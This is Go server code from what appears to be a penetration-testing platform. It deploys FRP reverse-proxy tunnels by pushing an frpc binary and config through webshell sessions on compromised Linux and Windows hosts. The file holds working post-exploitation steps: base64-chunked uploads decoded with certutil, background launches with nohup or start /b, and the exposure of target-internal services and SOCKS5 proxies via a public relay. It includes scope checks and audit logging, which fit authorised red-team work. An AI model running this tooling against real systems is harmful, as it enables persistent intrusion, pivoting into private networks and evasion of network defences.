package server

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/chu0119/pojun/webshell"
)

// 10：反向代理（FRP）——自包含实现（不依赖外部 sidecar）。
//  1. 通过 SSH 在「设置 → VPS 服务器」配置的公网服务器部署/更新 frps
//     （按需获取 frps/frpc 二进制，不入仓库；token 随机生成并持久化在 vault）。
//  2. 按代理类型生成 frpc.toml（frp ≥0.52 TOML 格式），经已登记 Webshell 会话
//     上传 frpc 二进制与配置到目标并后台启动，把目标 local_ip:local_port 经公网
//     frps 的 remote_port / 自定义域名暴露出来（tcp/udp/http/https/socks5）。
//  3. 每次部署写入 tunnels 台账（kind=reverse_proxy、adapter=frp），/c2 页展示；
//     停止时经会话 kill 远端 frpc 并删除目标临时文件，共享 frps 保持运行。

const (
	reverseProxyAdapter           = "frp"
	defaultReverseProxyBindPort   = frpDefaultBindPort
	defaultReverseProxyVhostHTTP  = frpDefaultVhostHTTP
	defaultReverseProxyVhostHTTPS = frpDefaultVhostHTTPS
)

var (
	frpTomlRemotePortRe = regexp.MustCompile(`(?m)^\s*remotePort\s*=\s*(\d+)\s*$`)
	frpHostValueRe      = regexp.MustCompile(`^[A-Za-z0-9._:-]+$`)
	frpDomainValueRe    = regexp.MustCompile(`^[A-Za-z0-9.-]+$`)
	winDrivePathRe      = regexp.MustCompile(`[A-Za-z]:\\[^\r\n"<>|&^]*`)
)

type reverseProxyRequest struct {
	Name         string
	ProxyType    string
	LocalIP      string
	LocalPort    int
	RemotePort   int
	CustomDomain string
}

type reverseProxyMeta struct {
	Engine         string `json:"engine"`
	CreatedBy      string `json:"created_by"`
	ProxyType      string `json:"proxy_type"`
	LocalIP        string `json:"local_ip"`
	LocalPort      int    `json:"local_port"`
	RemotePort     int    `json:"remote_port"`
	ServerAddr     string `json:"server_addr"`
	BindPort       int    `json:"bind_port"`
	VhostHTTPPort  int    `json:"vhost_http_port,omitempty"`
	VhostHTTPSPort int    `json:"vhost_https_port,omitempty"`
	CustomDomain   string `json:"custom_domain,omitempty"`
	ClientPlatform string `json:"client_platform"`
	TargetOS       string `json:"target_os"`
	RemoteDir      string `json:"remote_dir"`
	RemoteBin      string `json:"remote_bin"`
	RemoteProcess  string `json:"remote_process,omitempty"`
	RemotePID      int    `json:"remote_pid"`
	PublicAddr     string `json:"public_addr"`
	ShellType      string `json:"shell_type"`
	Lang           string `json:"lang"`
	SessionURL     string `json:"session_url"`
	SessionTaskID  int64  `json:"session_task_id"`
}

type frpTargetPlatform struct {
	GOOS        string
	Arch        string
	FRPPlatform string
}

type reverseProxyTargetDeploy struct {
	Platform      frpTargetPlatform
	RemoteDir     string
	RemoteBin     string
	RemoteProcess string
	PID           int
}

func reverseProxyNonce() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func normalizeReverseProxyType(raw string) (string, error) {
	t := strings.ToLower(strings.TrimSpace(raw))
	if t == "" {
		t = "tcp"
	}
	switch t {
	case "tcp", "udp", "http", "https", "socks5":
		return t, nil
	}
	return "", fmt.Errorf("不支持的 proxy_type %q（仅支持 tcp/udp/http/https/socks5）", raw)
}

func validateFRPValue(raw, field string, re *regexp.Regexp) (string, error) {
	v := strings.TrimSpace(raw)
	if v == "" {
		return "", nil
	}
	if len(v) > 253 || !re.MatchString(v) {
		return "", fmt.Errorf("%s 含有非法字符或格式不正确: %q", field, raw)
	}
	return v, nil
}

func parseFRPRemotePort(toml []byte) int {
	m := frpTomlRemotePortRe.FindSubmatch(toml)
	if len(m) != 2 {
		return 0
	}
	n, err := strconv.Atoi(string(m[1]))
	if err != nil || n <= 0 || n > 65535 {
		return 0
	}
	return n
}

func frpHostOnly(addr string) string {
	a := strings.TrimSpace(addr)
	if h, _, err := net.SplitHostPort(a); err == nil && h != "" {
		return h
	}
	return strings.Trim(a, "[]")
}

// reverseProxyPublicEndpoint computes the public access address for a deployed
// reverse proxy.
func reverseProxyPublicEndpoint(proxyType, serverAddr, customDomain string, vhostHTTPPort, vhostHTTPSPort, remotePort int) (entryPort int, publicAddr, socksAddr, httpAddr string, err error) {
	host := frpHostOnly(serverAddr)
	if host == "" {
		return 0, "", "", "", errors.New("缺少 FRP 服务器地址")
	}
	switch proxyType {
	case "tcp", "udp":
		if remotePort <= 0 || remotePort > 65535 {
			return 0, "", "", "", errors.New("需要显式指定 remote_port（1-65535）")
		}
		hp := net.JoinHostPort(host, strconv.Itoa(remotePort))
		return remotePort, hp, "", "", nil
	case "socks5":
		if remotePort <= 0 || remotePort > 65535 {
			return 0, "", "", "", errors.New("需要显式指定 remote_port（1-65535）")
		}
		hp := net.JoinHostPort(host, strconv.Itoa(remotePort))
		return remotePort, hp, "socks5://" + hp, "", nil
	case "http", "https":
		domain := strings.TrimSpace(customDomain)
		if domain == "" {
			return 0, "", "", "", errors.New("http/https 反向代理需要 custom_domain（或在设置 → VPS 服务器配置自定义域名）")
		}
		port := vhostHTTPPort
		scheme := "http"
		if proxyType == "https" {
			port = vhostHTTPSPort
			scheme = "https"
		}
		if port <= 0 || port > 65535 {
			return 0, "", "", "", errors.New("FRP vhost 端口未配置")
		}
		hp := domain
		standard := (scheme == "http" && port == 80) || (scheme == "https" && port == 443)
		if !standard {
			hp = net.JoinHostPort(domain, strconv.Itoa(port))
		}
		u := scheme + "://" + hp
		return port, u, "", u, nil
	}
	return 0, "", "", "", fmt.Errorf("不支持的 proxy_type %q", proxyType)
}

func parseUnamePlatform(out string) (frpTargetPlatform, error) {
	osName, machine := "", ""
	for _, raw := range strings.Split(out, "\n") {
		line := strings.ToLower(strings.TrimSpace(strings.Trim(raw, "\r")))
		if line == "" {
			continue
		}
		if osName == "" && strings.Contains(line, "linux") {
			osName = "linux"
		} else if osName == "" && strings.Contains(line, "darwin") {
			osName = "darwin"
		}
		if machine == "" && (strings.Contains(line, "x86_64") || strings.Contains(line, "amd64")) {
			machine = "amd64"
		} else if machine == "" && (strings.Contains(line, "aarch64") || strings.Contains(line, "arm64")) {
			machine = "arm64"
		}
	}
	if osName == "darwin" {
		return frpTargetPlatform{}, errors.New("目标系统 darwin 暂不支持反向代理（按需下载的 frpc 支持 linux/windows）")
	}
	if osName == "" {
		return frpTargetPlatform{}, fmt.Errorf("无法识别目标系统（uname 输出: %s）", truncateTunnelText(out, 160))
	}
	switch machine {
	case "amd64":
		return frpTargetPlatform{GOOS: "linux", Arch: "amd64", FRPPlatform: "linux_amd64"}, nil
	case "arm64":
		return frpTargetPlatform{GOOS: "linux", Arch: "arm64", FRPPlatform: "linux_arm64"}, nil
	}
	return frpTargetPlatform{}, fmt.Errorf("不支持的目标架构（uname 输出: %s；frpc 支持 x86_64/amd64 与 aarch64/arm64）", truncateTunnelText(out, 160))
}

func parseWindowsPlatform(out string) (frpTargetPlatform, error) {
	up := strings.ToUpper(out)
	switch {
	case strings.Contains(up, "AMD64") || strings.Contains(up, "X86_64"):
		return frpTargetPlatform{GOOS: "windows", Arch: "amd64", FRPPlatform: "windows_amd64"}, nil
	case strings.Contains(up, "ARM64"):
		return frpTargetPlatform{GOOS: "windows", Arch: "arm64", FRPPlatform: "windows_arm64"}, nil
	case strings.Contains(up, "X86") || strings.Contains(up, "I386") || strings.Contains(up, "I686"):
		return frpTargetPlatform{GOOS: "windows", Arch: "386", FRPPlatform: "windows_386"}, nil
	}
	return frpTargetPlatform{}, fmt.Errorf("无法识别 Windows 目标架构（输出: %s）", truncateTunnelText(out, 160))
}

// webshellExecWithSessionLock executes one command while holding the session
// lock, so reverse-proxy operations serialize with other webshell requests.
func (s *Server) webshellExecWithSessionLock(ctx context.Context, sess *webshellRow, client webshell.Client, cmd string, timeout time.Duration) (string, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	var out string
	var execErr error
	lockErr := wsSessionLocker().WithLock(ctx, sess.ID, func() error {
		cctx, cancel := context.WithTimeout(ctx, timeout)
		defer cancel()
		out, execErr = client.Exec(cctx, cmd)
		return execErr
	})
	if execErr != nil {
		return out, execErr
	}
	if lockErr != nil {
		return "", lockErr
	}
	return out, nil
}

func (s *Server) detectReverseProxyTarget(ctx context.Context, sess *webshellRow, client webshell.Client) (frpTargetPlatform, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	hint := strings.ToLower(strings.TrimSpace(sess.Platform))
	if strings.Contains(hint, "win") {
		out, err := s.webshellExecWithSessionLock(ctx, sess, client, `echo %PROCESSOR_ARCHITECTURE%`, 20*time.Second)
		if err != nil {
			return frpTargetPlatform{}, fmt.Errorf("检测目标系统架构失败: %w", err)
		}
		return parseWindowsPlatform(out)
	}
	out, uerr := s.webshellExecWithSessionLock(ctx, sess, client, `uname -s; uname -m`, 20*time.Second)
	if uerr == nil {
		if p, perr := parseUnamePlatform(out); perr == nil {
			return p, nil
		} else if strings.Contains(strings.ToLower(out), "darwin") {
			return frpTargetPlatform{}, perr
		} else if hint != "" {
			return frpTargetPlatform{}, perr
		}
	}
	if hint == "" || strings.Contains(hint, "win") {
		wout, werr := s.webshellExecWithSessionLock(ctx, sess, client, `echo %PROCESSOR_ARCHITECTURE%`, 20*time.Second)
		if werr == nil {
			if p, perr := parseWindowsPlatform(wout); perr == nil {
				return p, nil
			} else {
				return frpTargetPlatform{}, perr
			}
		}
		if uerr != nil {
			return frpTargetPlatform{}, fmt.Errorf("检测目标系统架构失败: unix: %v; windows: %v", uerr, werr)
		}
	}
	return frpTargetPlatform{}, fmt.Errorf("无法识别目标系统/架构: %s", truncateTunnelText(out, 200))
}

// uploadTargetFile writes bytes to the target with client.Write (supported by
// PHP/Behinder/ASPX/JSP eval clients); command-only clients fall back to shell
// base64 chunks.
func uploadTargetFile(ctx context.Context, client webshell.Client, goos, remotePath string, data []byte, execCmd func(cmd string, timeout time.Duration) (string, error)) error {
	if _, err := client.Write(ctx, remotePath, data, false); err == nil {
		return nil
	} else if !errors.Is(err, webshell.ErrUnsupported) {
		return err
	}
	if goos == "windows" {
		return uploadTargetFileWindows(remotePath, data, execCmd)
	}
	return uploadTargetFileUnix(remotePath, data, execCmd)
}

func uploadTargetFileUnix(remotePath string, data []byte, execCmd func(cmd string, timeout time.Duration) (string, error)) error {
	const chunkSize = 48 * 1024
	if len(data) == 0 {
		if _, err := execCmd("rm -f "+shellQuote(remotePath), 20*time.Second); err != nil {
			return err
		}
		return nil
	}
	for off := 0; off < len(data); off += chunkSize {
		end := off + chunkSize
		if end > len(data) {
			end = len(data)
		}
		redir := ">>"
		if off == 0 {
			redir = ">"
		}
		b64 := encodeBase64(data[off:end])
		cmd := fmt.Sprintf("printf '%%s' '%s' | base64 -d %s %s", b64, redir, shellQuote(remotePath))
		if _, err := execCmd(cmd, 30*time.Second); err != nil {
			return err
		}
	}
	out, err := execCmd("wc -c < "+shellQuote(remotePath), 20*time.Second)
	if err != nil {
		return err
	}
	fields := strings.Fields(out)
	if len(fields) == 0 || fields[0] != strconv.Itoa(len(data)) {
		return fmt.Errorf("远端文件大小校验失败（期望 %d 字节，得到 %q）", len(data), truncateTunnelText(out, 80))
	}
	return nil
}

func uploadTargetFileWindows(remotePath string, data []byte, execCmd func(cmd string, timeout time.Duration) (string, error)) error {
	b64 := encodeBase64(data)
	b64Path := remotePath + ".b64"
	if _, err := execCmd(`del /F /Q "`+b64Path+`" >nul 2>&1`, 20*time.Second); err != nil {
		return err
	}
	const chunkSize = 3000
	for off, first := 0, true; off < len(b64); off += chunkSize {
		end := off + chunkSize
		if end > len(b64) {
			end = len(b64)
		}
		redir := ">>"
		if first {
			redir = ">"
			first = false
		}
		cmd := fmt.Sprintf(`echo %s %s"%s"`, b64[off:end], redir, b64Path)
		if _, err := execCmd(cmd, 30*time.Second); err != nil {
			return err
		}
	}
	if _, err := execCmd(`certutil -decode "`+b64Path+`" "`+remotePath+`" >nul 2>&1`, 60*time.Second); err != nil {
		return err
	}
	out, err := execCmd(`if exist "`+remotePath+`" (echo FRPOK) else (echo FRPFAIL)`, 20*time.Second)
	if err != nil {
		return err
	}
	if !strings.Contains(out, "FRPOK") {
		return fmt.Errorf("远端文件写入校验失败（certutil 解码失败）")
	}
	_, _ = execCmd(`del /F /Q "`+b64Path+`" >nul 2>&1`, 20*time.Second)
	return nil
}

func encodeBase64(b []byte) string {
	return base64.StdEncoding.EncodeToString(b)
}

func reverseProxyCleanupCommand(goos, remoteDir, remoteBin, remoteProcess string, pid int) string {
	if goos == "windows" {
		image := strings.TrimSpace(remoteProcess)
		if image == "" {
			slash := strings.LastIndexAny(remoteBin, `\/`)
			image = remoteBin[slash+1:]
		}
		return fmt.Sprintf(`taskkill /F /IM "%s" >nul 2>&1 & rmdir /S /Q "%s" >nul 2>&1`, image, remoteDir)
	}
	var b strings.Builder
	if remoteDir != "" {
		pidFile := strings.TrimRight(remoteDir, "/") + "/frpc.pid"
		fmt.Fprintf(&b, "if [ -f %s ]; then kill \"$(cat %s)\" 2>/dev/null || true; fi; ",
			shellQuote(pidFile), shellQuote(pidFile))
	}
	if pid > 0 {
		fmt.Fprintf(&b, "kill %d 2>/dev/null || true; ", pid)
	}
	if remoteDir != "" {
		b.WriteString("rm -rf " + shellQuote(remoteDir))
	}
	return strings.TrimSpace(b.String())
}

func parseRemotePID(out string) int {
	for _, line := range strings.Split(out, "\n") {
		t := strings.TrimSpace(strings.Trim(line, "\r"))
		if t == "" {
			continue
		}
		if n, err := strconv.Atoi(t); err == nil && n > 0 {
			return n
		}
	}
	return 0
}

func parseWindowsTempDir(out string) string {
	for _, line := range strings.Split(out, "\n") {
		t := strings.TrimSpace(strings.Trim(line, "\r"))
		if t == "" {
			continue
		}
		if m := winDrivePathRe.FindString(t); m != "" {
			m = strings.TrimRight(strings.TrimSpace(m), `\/`)
			if m != "" {
				return m
			}
		}
	}
	return `C:\Windows\Temp`
}

func (s *Server) deployFRPCToTarget(ctx context.Context, sess *webshellRow, client webshell.Client, platform frpTargetPlatform, configBytes, binBytes []byte) (*reverseProxyTargetDeploy, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	nonce := reverseProxyNonce()
	var deploy *reverseProxyTargetDeploy
	var deployErr error
	err := wsSessionLocker().WithLock(ctx, sess.ID, func() error {
		execCmd := func(cmd string, timeout time.Duration) (string, error) {
			cctx, cancel := context.WithTimeout(ctx, timeout)
			defer cancel()
			return client.Exec(cctx, cmd)
		}
		uploadCtx, cancel := context.WithTimeout(ctx, 5*time.Minute)
		defer cancel()

		if platform.GOOS == "windows" {
			tempOut, _ := execCmd(`echo %TEMP%`, 20*time.Second)
			tempDir := parseWindowsTempDir(tempOut)
			dir := tempDir + `\pojun-frp-` + nonce
			exeName := "frpc-" + nonce + ".exe"
			binPath := dir + `\` + exeName
			cfgPath := dir + `\frpc.toml`
			_, _ = execCmd(`mkdir "`+dir+`"`, 20*time.Second)
			cleanup := func() {
				cctx, c := context.WithTimeout(context.Background(), 20*time.Second)
				_, _ = client.Exec(cctx, reverseProxyCleanupCommand("windows", dir, binPath, exeName, 0))
				c()
			}
			if err := uploadTargetFile(uploadCtx, client, "windows", binPath, binBytes, execCmd); err != nil {
				cleanup()
				return fmt.Errorf("上传 frpc.exe 失败: %w", err)
			}
			if err := uploadTargetFile(uploadCtx, client, "windows", cfgPath, configBytes, execCmd); err != nil {
				cleanup()
				return fmt.Errorf("上传 frpc.toml 失败: %w", err)
			}
			startCmd := fmt.Sprintf(`cd /d "%s" && start "" /b %s -c frpc.toml > frpc.log 2>&1`, dir, exeName)
			if _, err := execCmd(startCmd, 30*time.Second); err != nil {
				cleanup()
				return fmt.Errorf("启动远端 frpc 失败: %w", err)
			}
			verifyCmd := fmt.Sprintf(`ping -n 2 127.0.0.1 >nul & tasklist /FI "IMAGENAME eq %s" /NH | find /I "%s" >nul && echo FRPALIVE || echo FRPDEAD`, exeName, exeName)
			vout, verr := execCmd(verifyCmd, 40*time.Second)
			if verr != nil || !strings.Contains(strings.ToUpper(vout), "FRPALIVE") {
				logOut, _ := execCmd(`type "`+dir+`\frpc.log"`, 20*time.Second)
				cleanup()
				msg := strings.TrimSpace(logOut)
				if msg == "" {
					msg = strings.TrimSpace(vout)
				}
				if msg == "" && verr != nil {
					msg = verr.Error()
				}
				return fmt.Errorf("远端 frpc 启动校验失败: %s", truncateTunnelText(msg, 600))
			}
			deploy = &reverseProxyTargetDeploy{
				Platform: platform, RemoteDir: dir, RemoteBin: binPath,
				RemoteProcess: exeName, PID: 0,
			}
			return nil
		}

		dir := "/tmp/pojun-frp-" + nonce
		binPath := dir + "/frpc"
		cfgPath := dir + "/frpc.toml"
		cleanup := func() {
			cctx, c := context.WithTimeout(context.Background(), 20*time.Second)
			_, _ = client.Exec(cctx, reverseProxyCleanupCommand("linux", dir, binPath, "", 0))
			c()
		}
		if _, err := execCmd("mkdir -p "+shellQuote(dir), 20*time.Second); err != nil {
			return fmt.Errorf("创建远端目录失败: %w", err)
		}
		if err := uploadTargetFile(uploadCtx, client, "linux", binPath, binBytes, execCmd); err != nil {
			cleanup()
			return fmt.Errorf("上传 frpc 失败: %w", err)
		}
		if err := uploadTargetFile(uploadCtx, client, "linux", cfgPath, configBytes, execCmd); err != nil {
			cleanup()
			return fmt.Errorf("上传 frpc.toml 失败: %w", err)
		}
		if _, err := execCmd("chmod 755 "+shellQuote(binPath), 20*time.Second); err != nil {
			cleanup()
			return fmt.Errorf("设置 frpc 可执行权限失败: %w", err)
		}
		startCmd := fmt.Sprintf("cd %s && { nohup ./frpc -c frpc.toml > frpc.log 2>&1 < /dev/null & echo $! > frpc.pid; } && cat frpc.pid",
			shellQuote(dir))
		sout, serr := execCmd(startCmd, 30*time.Second)
		if serr != nil {
			cleanup()
			return fmt.Errorf("启动远端 frpc 失败: %w", serr)
		}
		pid := parseRemotePID(sout)
		pidFile := dir + "/frpc.pid"
		verifyCmd := fmt.Sprintf("sleep 1; if [ -s %s ] && kill -0 \"$(cat %s)\" 2>/dev/null; then echo FRPALIVE; else echo FRPDEAD; fi",
			shellQuote(pidFile), shellQuote(pidFile))
		vout, verr := execCmd(verifyCmd, 40*time.Second)
		if verr != nil || !strings.Contains(vout, "FRPALIVE") {
			logOut, _ := execCmd("tail -n 20 "+shellQuote(dir+"/frpc.log")+" 2>/dev/null || true", 20*time.Second)
			cleanup()
			msg := strings.TrimSpace(logOut)
			if msg == "" {
				msg = strings.TrimSpace(vout)
			}
			if msg == "" && verr != nil {
				msg = verr.Error()
			}
			return fmt.Errorf("远端 frpc 启动校验失败: %s", truncateTunnelText(msg, 600))
		}
		deploy = &reverseProxyTargetDeploy{
			Platform: platform, RemoteDir: dir, RemoteBin: binPath, PID: pid,
		}
		return nil
	})
	if err != nil {
		deployErr = err
	}
	if deployErr != nil {
		return nil, deployErr
	}
	if deploy == nil {
		return nil, errors.New("远端 frpc 部署未返回结果")
	}
	return deploy, nil
}

// buildFRPCTOML renders the frpc TOML configuration for one proxy.
func buildFRPCTOML(serverAddr string, serverPort int, token, proxyName, proxyType, localIP string, localPort, remotePort int, customDomain string) []byte {
	var b strings.Builder
	fmt.Fprintf(&b, "serverAddr = %q\n", serverAddr)
	fmt.Fprintf(&b, "serverPort = %d\n", serverPort)
	b.WriteString("loginFailExit = false\n")
	b.WriteString("auth.method = \"token\"\n")
	fmt.Fprintf(&b, "auth.token = %q\n", token)
	b.WriteString("\n[[proxies]]\n")
	fmt.Fprintf(&b, "name = %q\n", proxyName)
	fmt.Fprintf(&b, "type = %q\n", proxyType)
	fmt.Fprintf(&b, "localIP = %q\n", localIP)
	fmt.Fprintf(&b, "localPort = %d\n", localPort)
	switch proxyType {
	case "http", "https":
		fmt.Fprintf(&b, "customDomains = [%q]\n", customDomain)
	default:
		fmt.Fprintf(&b, "remotePort = %d\n", remotePort)
	}
	return []byte(b.String())
}

func isLoopbackHostIP(host string) bool {
	h := strings.Trim(strings.TrimSpace(host), "[]")
	if strings.EqualFold(h, "localhost") {
		return true
	}
	ip := net.ParseIP(h)
	return ip != nil && ip.IsLoopback()
}

// startReverseProxy deploys frps (via SSH, reusing persisted token) and frpc
// (via the webshell session), records the ledger row, and returns it.
func (s *Server) startReverseProxy(ctx context.Context, taskID int64, sess *webshellRow, req reverseProxyRequest, createdBy string) (*tunnelRow, error) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return nil, errors.New("数据库不可用")
	}
	if sess == nil {
		return nil, errors.New("会话不存在")
	}
	if ctx == nil {
		ctx = context.Background()
	}
	proxyType, err := normalizeReverseProxyType(req.ProxyType)
	if err != nil {
		return nil, err
	}
	req.ProxyType = proxyType
	req.LocalIP = strings.TrimSpace(req.LocalIP)
	if req.LocalIP == "" {
		req.LocalIP = "127.0.0.1"
	}
	if _, err := validateFRPValue(req.LocalIP, "local_ip", frpHostValueRe); err != nil {
		return nil, err
	}
	if req.LocalPort <= 0 || req.LocalPort > 65535 {
		return nil, errors.New("local_port 必填且必须在 1-65535 之间")
	}
	if req.RemotePort < 0 || req.RemotePort > 65535 {
		return nil, fmt.Errorf("remote_port 不合法: %d（1-65535）", req.RemotePort)
	}
	if proxyType == "http" || proxyType == "https" {
		req.CustomDomain, err = validateFRPValue(req.CustomDomain, "custom_domain", frpDomainValueRe)
		if err != nil {
			return nil, err
		}
		req.RemotePort = 0
	} else {
		req.CustomDomain = ""
		if req.RemotePort <= 0 {
			return nil, fmt.Errorf("%s 类型反向代理必须指定 remote_port（公网 frps 暴露端口 1-65535）", proxyType)
		}
	}
	if err := s.webshellScopeCheck(taskID, sess.URL); err != nil {
		return nil, err
	}
	// Target-side local service: loopback is target-local (not our host), so only
	// non-loopback local_ip targets are checked against the task scope.
	if taskID > 0 && !isLoopbackHostIP(req.LocalIP) {
		if checker := s.tunnelChecker(taskID); checker != nil {
			target := net.JoinHostPort(req.LocalIP, strconv.Itoa(req.LocalPort))
			if ok, reason := checker.Check(target); !ok {
				return nil, fmt.Errorf("%s（反向代理本地目标超出任务 scope）", reason)
			}
		}
	}
	cfg, err := s.frpResolvedConfig(ctx)
	if err != nil {
		return nil, err
	}
	if !s.frpConfigured(cfg) {
		return nil, errors.New("尚未配置公网服务器：请先在「设置 → VPS 服务器」填写 SSH 主机、SSH 用户与密码（或私钥）并保存")
	}
	serverAddr := strings.TrimSpace(cfg.ServerAddr)
	if serverAddr == "" {
		serverAddr = strings.TrimSpace(cfg.SSHHost)
	}
	if proxyType == "http" || proxyType == "https" {
		if req.CustomDomain == "" {
			d, derr := validateFRPValue(cfg.CustomDomain, "custom_domain", frpDomainValueRe)
			if derr != nil {
				return nil, derr
			}
			req.CustomDomain = d
		}
		if req.CustomDomain == "" {
			return nil, errors.New("http/https 类型反向代理需要 custom_domain（或在设置 → VPS 服务器配置自定义域名）")
		}
	}
	if !webshellIsSessionRow(sess) {
		return nil, errors.New("反向代理需要协议型 Webshell 会话（php/phpcmd/aspx/jspjs/phpenc/jspenc 等，需支持命令执行与写文件）")
	}
	client, err := s.webshellClientForRow(ctx, sess)
	if err != nil {
		return nil, err
	}
	platform, err := s.detectReverseProxyTarget(ctx, sess, client)
	if err != nil {
		return nil, err
	}
	token, err := s.frpEnsureToken(ctx, &cfg)
	if err != nil {
		return nil, err
	}
	// 1) Deploy/refresh frps on the public server over SSH (direct TCP, no proxy).
	sshClient, err := dialFRPSSH(ctx, cfg)
	if err != nil {
		return nil, err
	}
	defer sshClient.Close()
	sshp, err := frpSSHDetectPlatform(ctx, sshClient)
	if err != nil {
		return nil, err
	}
	frpsBin, err := s.ensureFRPBinary(ctx, cfg.Version, sshp.GOOS, sshp.Arch, "frps", cfg.DownloadURL)
	if err != nil {
		return nil, fmt.Errorf("获取 frps 失败: %w", err)
	}
	s.frpRelayMu.Lock()
	deployErr := s.deployFRPSViaSSH(ctx, sshClient, cfg, frpsBin, token)
	s.frpRelayMu.Unlock()
	if deployErr != nil {
		return nil, deployErr
	}
	// 2) Build frpc config, fetch frpc binary for the target platform.
	frpcBin, err := s.ensureFRPBinary(ctx, cfg.Version, platform.GOOS, platform.Arch, "frpc", cfg.DownloadURL)
	if err != nil {
		return nil, fmt.Errorf("获取 frpc 失败: %w", err)
	}
	proxyName := "pojun-rp-" + reverseProxyNonce()
	tomlBytes := buildFRPCTOML(serverAddr, cfg.BindPort, token, proxyName, proxyType, req.LocalIP, req.LocalPort, req.RemotePort, req.CustomDomain)
	entryPort, publicAddr, socksAddr, httpAddr, err := reverseProxyPublicEndpoint(proxyType, serverAddr, req.CustomDomain, cfg.VhostHTTPPort, cfg.VhostHTTPSPort, req.RemotePort)
	if err != nil {
		return nil, err
	}
	remotePort := req.RemotePort
	if remotePort == 0 {
		remotePort = parseFRPRemotePort(tomlBytes)
	}
	deploy, err := s.deployFRPCToTarget(ctx, sess, client, platform, tomlBytes, frpcBin)
	if err != nil {
		return nil, fmt.Errorf("向目标部署 frpc 失败: %w", err)
	}
	if strings.TrimSpace(req.Name) == "" {
		req.Name = "反向代理 · " + sess.Name
	}
	if strings.TrimSpace(createdBy) == "" {
		createdBy = "ui"
	}
	meta := reverseProxyMeta{
		Engine:         "frp",
		CreatedBy:      createdBy,
		ProxyType:      proxyType,
		LocalIP:        req.LocalIP,
		LocalPort:      req.LocalPort,
		RemotePort:     remotePort,
		ServerAddr:     serverAddr,
		BindPort:       cfg.BindPort,
		VhostHTTPPort:  cfg.VhostHTTPPort,
		VhostHTTPSPort: cfg.VhostHTTPSPort,
		CustomDomain:   req.CustomDomain,
		ClientPlatform: platform.FRPPlatform,
		TargetOS:       platform.GOOS,
		RemoteDir:      deploy.RemoteDir,
		RemoteBin:      deploy.RemoteBin,
		RemoteProcess:  deploy.RemoteProcess,
		RemotePID:      deploy.PID,
		PublicAddr:     publicAddr,
		ShellType:      sess.ShellType,
		Lang:           sess.Lang,
		SessionURL:     sess.URL,
		SessionTaskID:  sess.TaskID,
	}
	metaBytes, _ := json.Marshal(meta)
	row, err := s.createTunnel(tunnelInput{
		TaskID:       taskID,
		SessionID:    sess.ID,
		Adapter:      reverseProxyAdapter,
		Kind:         reverseProxyKind,
		Name:         req.Name,
		Status:       "running",
		EntryPort:    entryPort,
		Target:       net.JoinHostPort(req.LocalIP, strconv.Itoa(req.LocalPort)),
		SocksAddr:    socksAddr,
		HTTPAddr:     httpAddr,
		PidRemote:    deploy.PID,
		MetadataJSON: string(metaBytes),
	})
	if err != nil {
		cctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
		_ = wsSessionLocker().WithLock(cctx, sess.ID, func() error {
			_, _ = client.Exec(cctx, reverseProxyCleanupCommand(platform.GOOS, deploy.RemoteDir, deploy.RemoteBin, deploy.RemoteProcess, deploy.PID))
			return nil
		})
		cancel()
		return nil, fmt.Errorf("记录反向代理台账失败: %w", err)
	}
	s.recordWebshellAudit(sess.ID, sess.TaskID, "tunnel",
		fmt.Sprintf("reverse_proxy_deploy %s %s:%d -> %s", proxyType, req.LocalIP, req.LocalPort, publicAddr),
		"反向代理已启动（frpc 远端部署）", true, 0, 200)
	return row, nil
}

func reverseProxyMetaOf(row *tunnelRow) reverseProxyMeta {
	var meta reverseProxyMeta
	if row != nil {
		_ = json.Unmarshal([]byte(row.MetadataJSON), &meta)
	}
	return meta
}

// stopReverseProxyTunnel kills the remote frpc process and removes its files
// through the session, then marks the ledger row stopped. The shared frps relay
// on the public server is intentionally left running.
func (s *Server) stopReverseProxyTunnel(ctx context.Context, id int64, reason string) (*tunnelRow, error) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return nil, errors.New("数据库不可用")
	}
	if ctx == nil {
		ctx = context.Background()
	}
	row, err := s.getTunnel(id)
	if err != nil {
		return nil, err
	}
	if row == nil {
		return nil, nil
	}
	if row.Status != "running" && row.StoppedAt != "" {
		return row, nil
	}
	meta := reverseProxyMetaOf(row)
	cleanupErr := ""
	sess, _, gerr := s.webshellByID(row.SessionID)
	if gerr != nil {
		cleanupErr = "读取会话失败: " + gerr.Error()
	} else if sess == nil {
		cleanupErr = fmt.Sprintf("会话 #%d 不存在，无法清理远端 frpc", row.SessionID)
	} else if s.webshellScopeCheck(sess.TaskID, sess.URL) != nil {
		cleanupErr = "会话 URL 不在任务 scope 内，拒绝连接清理远端 frpc"
	} else if cl, cerr := s.webshellClientForRow(ctx, sess); cerr != nil {
		cleanupErr = "创建会话客户端失败: " + cerr.Error()
	} else {
		goos := meta.TargetOS
		if goos == "" && strings.Contains(strings.ToLower(sess.Platform), "win") {
			goos = "windows"
		}
		cmd := reverseProxyCleanupCommand(goos, meta.RemoteDir, meta.RemoteBin, meta.RemoteProcess, meta.RemotePID)
		if cmd != "" {
			cctx, cancel := context.WithTimeout(ctx, 30*time.Second)
			lockErr := wsSessionLocker().WithLock(cctx, sess.ID, func() error {
				_, e := cl.Exec(cctx, cmd)
				return e
			})
			cancel()
			if lockErr != nil {
				cleanupErr = "清理远端 frpc 失败: " + lockErr.Error()
			}
		}
	}
	stopReason := ""
	if cleanupErr != "" {
		stopReason = cleanupErr
	}
	updated, uerr := s.stopTunnelRow(id, stopReason)
	if uerr != nil {
		return nil, uerr
	}
	if updated != nil && cleanupErr == "" && row.SessionID > 0 {
		s.recordWebshellAudit(row.SessionID, row.TaskID, "tunnel", fmt.Sprintf("reverse_proxy_teardown #%d", row.ID), "已停止远端 frpc 并清理文件", true, 0, 200)
	}
	return updated, nil
}
